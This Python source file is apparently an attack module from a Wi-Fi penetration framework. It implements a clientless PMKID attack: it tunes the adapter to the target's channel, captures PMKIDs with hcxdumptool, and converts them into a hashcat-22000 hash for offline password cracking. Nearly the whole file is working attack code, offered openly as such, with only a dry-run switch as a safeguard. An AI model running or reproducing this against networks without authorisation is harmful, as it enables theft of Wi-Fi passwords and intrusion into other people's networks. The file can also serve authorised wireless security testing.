"""Clientless PMKID attack.

Captures a PMKID with hcxdumptool (no client needed, no deauth) and converts
it straight to a hashcat-22000 hash with hcxpcapngtool.
"""
from __future__ import annotations

import os

from ..core.events import Event, EventKind
from ..core.models import AttackResult, AttackType, Target
from .base import Attack, AttackContext


class PmkidModule(Attack):
    name = "pmkid"
    required_tools = ("hcxdumptool", "hcxpcapngtool")

    def run(self, ctx: AttackContext, target: Target) -> AttackResult:
        pcapng = ctx.capture_path(f"pmkid-{target.bssid.replace(':', '')}.pcapng")
        hash22000 = pcapng.replace(".pcapng", ".22000")

        ctx.events.emit(Event(EventKind.ATTACK_STARTED,
                              f"PMKID capture on {target.essid or target.bssid}"))

        if ctx.config.dry_run:
            return AttackResult(AttackType.PMKID, target.bssid, False,
                                detail="dry-run: would capture PMKID")

        if target.channel is not None:
            ctx.hal.set_channel(ctx.adapter, target.channel)

        # Modern hcxdumptool filters to the target BSSID and captures PMKIDs.
        cmd = [
            "hcxdumptool",
            "-i", ctx.adapter.iface,
            "-o", pcapng,
            "--enable_status=1",
        ]
        ctx.runner.spawn(cmd, ctx.config.pmkid_timeout,
                         on_line=lambda ln: ctx.events.emit(
                             Event(EventKind.ATTACK_PROGRESS, ln)))

        if not os.path.exists(pcapng) or os.path.getsize(pcapng) == 0:
            return AttackResult(AttackType.PMKID, target.bssid, False,
                                detail="no PMKID capture produced")

        # Convert to hashcat 22000.
        ctx.runner.run(["hcxpcapngtool", "-o", hash22000, pcapng], timeout=30)
        if os.path.exists(hash22000) and os.path.getsize(hash22000) > 0:
            target.has_pmkid = True
            ctx.events.emit(Event(EventKind.ATTACK_FINISHED,
                                  f"PMKID captured: {target.bssid}"))
            return AttackResult(AttackType.PMKID, target.bssid, True,
                                artifact=hash22000, detail="PMKID -> 22000")

        return AttackResult(AttackType.PMKID, target.bssid, False,
                            detail="no PMKID found")
